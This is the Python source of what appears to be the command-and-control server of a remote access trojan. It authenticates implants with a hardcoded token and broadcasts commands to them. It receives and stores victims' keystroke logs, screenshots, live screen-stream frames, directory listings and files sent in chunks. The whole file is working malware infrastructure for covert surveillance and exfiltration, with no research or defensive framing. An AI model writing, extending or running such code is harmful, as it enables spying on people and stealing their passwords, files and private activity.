import socket
import threading
import base64
import time
import os
import sys
from datetime import datetime

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), '..')))

from common.protocol import create_message, parse_message

HOST = "0.0.0.0"
PORT = 54321
VALID_TOKEN = "secret123"

clients = {}
download_buffer = {}
stream_frames = {}  # NEW: client_id -> latest frame data


def broadcast_command(action: str, data: dict = None, target_id: str = None):
    msg = create_message("COMMAND", action, data or {}, target_id or "")
    for cid, (conn, _) in list(clients.items()):
        if target_id is None or cid == target_id:
            try:
                conn.send(msg.encode('utf-8'))
            except:
                print(f"[SERVER] Failed to send to {cid}")


def handle_client(conn, addr, log_callback=None, screenshot_callback=None, 
                   keylog_callback=None, stream_callback=None):  # NEW: stream_callback
    client_id = None
    buffer = ""
    print(f"[SERVER] New connection: {addr}")
    if log_callback:
        log_callback(f"[SERVER] New connection: {addr}")

    try:
        while True:
            data = conn.recv(8192).decode('utf-8')  # Increased buffer for stream
            if not data:
                break
            buffer += data
            while '\n' in buffer:
                line, buffer = buffer.split('\n', 1)
                if not line.strip():
                    continue
                try:
                    msg = parse_message(line)
                except Exception as e:
                    print(f"[INVALID] {e}")
                    if log_callback:
                        log_callback(f"[INVALID] {e}")
                    continue

                msg_type = msg.get("type")
                client_id = msg.get("client_id") or f"{addr[0]}:{addr[1]}"

                # === AUTH ===
                if msg_type == "AUTH":
                    token = msg.get("data", {}).get("token")
                    if token == VALID_TOKEN:
                        clients[client_id] = (conn, addr)
                        print(f"[AUTH OK] {client_id}")
                        if log_callback:
                            log_callback(f"[AUTH OK] {client_id}")
                        conn.send(create_message("RESPONSE", "AUTH_OK", {"msg": "OK"}, client_id).encode('utf-8'))
                    else:
                        conn.send(create_message("ERROR", "AUTH_FAIL", {"msg": "Invalid token"}).encode('utf-8'))
                        conn.close()
                        return

                elif msg_type == "HEARTBEAT":
                    continue

                # === DATA ===
                elif msg_type == "DATA":
                    action = msg.get("action")

                    if action == "SYSINFO":
                        info = msg['data']
                        print(f"[SYSINFO] {client_id}: {info}")
                        if log_callback:
                            log_callback(f"[SYSINFO] {client_id}: {info}")

                    elif action == "SCREENSHOT":
                        img_b64 = msg['data'].get('img', '')
                        if img_b64:
                            img_bytes = base64.b64decode(img_b64)
                            os.makedirs("screenshots", exist_ok=True)
                            timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
                            filename = os.path.join("screenshots", f"screenshot_{client_id}_{timestamp}.png")
                            with open(filename, "wb") as f:
                                f.write(img_bytes)
                            print(f"[SCREENSHOT] Saved: {filename}")
                            if log_callback:
                                log_callback(f"[SCREENSHOT] Saved: {filename}")
                            if screenshot_callback:
                                screenshot_callback(img_bytes)

                    elif action == "KEYLOG":
                        log_text = msg['data'].get('log', '')
                        if log_text:
                            os.makedirs("logs", exist_ok=True)
                            log_file = os.path.join("logs", f"keylog_{client_id}.txt")
                            with open(log_file, "a", encoding="utf-8") as f:
                                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                                f.write(f"[{timestamp}] {log_text}\n")
                            print(f"[KEYLOG] {client_id}: {log_text}")
                            if log_callback:
                                log_callback(f"[KEYLOG] {client_id}: {log_text}")
                            if keylog_callback:
                                keylog_callback(client_id, log_text)

                    elif action == "FILE_LIST":
                        path = msg['data'].get('path', '.')
                        dirs = msg['data'].get('dirs', [])
                        files = msg['data'].get('files', [])
                        print(f"[FILE LIST] {client_id} {path}:")
                        if log_callback:
                            log_callback(f"[FILE LIST] {client_id} {path}:")
                        for d in dirs:
                            if log_callback:
                                log_callback(f"  [D] {d}")
                        for f in files:
                            if log_callback:
                                log_callback(f"  [F] {f}")

                    elif action == "FILE_CHUNK":
                        path = msg['data'].get('path')
                        chunk_id = msg['data'].get('chunk_id')
                        data = msg['data'].get('data')
                        if client_id not in download_buffer:
                            download_buffer[client_id] = {}
                        if path not in download_buffer[client_id]:
                            download_buffer[client_id][path] = []
                        download_buffer[client_id][path].append((chunk_id, data))
                        if chunk_id == -1:
                            chunks = sorted(download_buffer[client_id][path], key=lambda x: x[0])
                            filename = os.path.basename(path)
                            with open(filename, "wb") as f:
                                for _, b64 in chunks:
                                    if b64:
                                        f.write(base64.b64decode(b64))
                            print(f"[DOWNLOAD] Saved: {filename}")
                            if log_callback:
                                log_callback(f"[DOWNLOAD] Saved: {filename}")
                            del download_buffer[client_id][path]

                    # === NEW: Handle stream frames ===
                    elif action == "STREAM_FRAME":
                        frame_b64 = msg['data'].get('frame', '')
                        resolution = msg['data'].get('resolution', [800, 600])
                        screen_size = msg['data'].get('screen_size', [1920, 1080])
                        
                        if frame_b64:
                            # Store latest frame
                            stream_frames[client_id] = {
                                'frame': frame_b64,
                                'resolution': resolution,
                                'screen_size': screen_size,
                                'timestamp': time.time()
                            }
                            
                            # Call callback if provided
                            if stream_callback:
                                try:
                                    img_bytes = base64.b64decode(frame_b64)
                                    stream_callback(client_id, img_bytes, resolution, screen_size)
                                except Exception as e:
                                    print(f"[STREAM ERROR] {e}")

                # === RESPONSE ===
                elif msg_type == "RESPONSE":
                    action = msg.get("action")
                    result = msg.get("data", {})
                    print(f"[RESPONSE] {client_id} - {action}: {result}")
                    if log_callback:
                        log_callback(f"[RESPONSE] {client_id} - {action}: {result}")

    except Exception as e:
        print(f"[ERROR] {addr}: {e}")
        if log_callback:
            log_callback(f"[ERROR] {addr}: {e}")
    finally:
        if client_id:
            if client_id in clients:
                del clients[client_id]
            if client_id in stream_frames:
                del stream_frames[client_id]
        conn.close()
        print(f"[DISCONNECTED] {addr}")
        if log_callback:
            log_callback(f"[DISCONNECTED] {addr}")


def start_server(log_callback=None, screenshot_callback=None, 
                 keylog_callback=None, stream_callback=None):  # NEW: stream_callback
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((HOST, PORT))
    server.listen(10)
    print(f"[SERVER] Listening on {HOST}:{PORT}")
    if log_callback:
        log_callback(f"[SERVER] Listening on {HOST}:{PORT}")

    def accept_loop():
        while True:
            conn, addr = server.accept()
            thread = threading.Thread(
                target=handle_client,
                args=(conn, addr, log_callback, screenshot_callback, 
                      keylog_callback, stream_callback),
                daemon=True
            )
            thread.start()

    threading.Thread(target=accept_loop, daemon=True).start()
    return server